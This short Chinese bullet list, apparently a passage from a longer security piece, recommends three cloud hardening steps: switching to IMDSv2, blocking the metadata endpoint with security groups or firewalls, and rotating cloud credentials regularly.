- 使用**实例元数据服务v2**（IMDSv2）替代v1
- 配置**安全组/防火墙**阻止元数据端点访问
- 定期轮换云凭证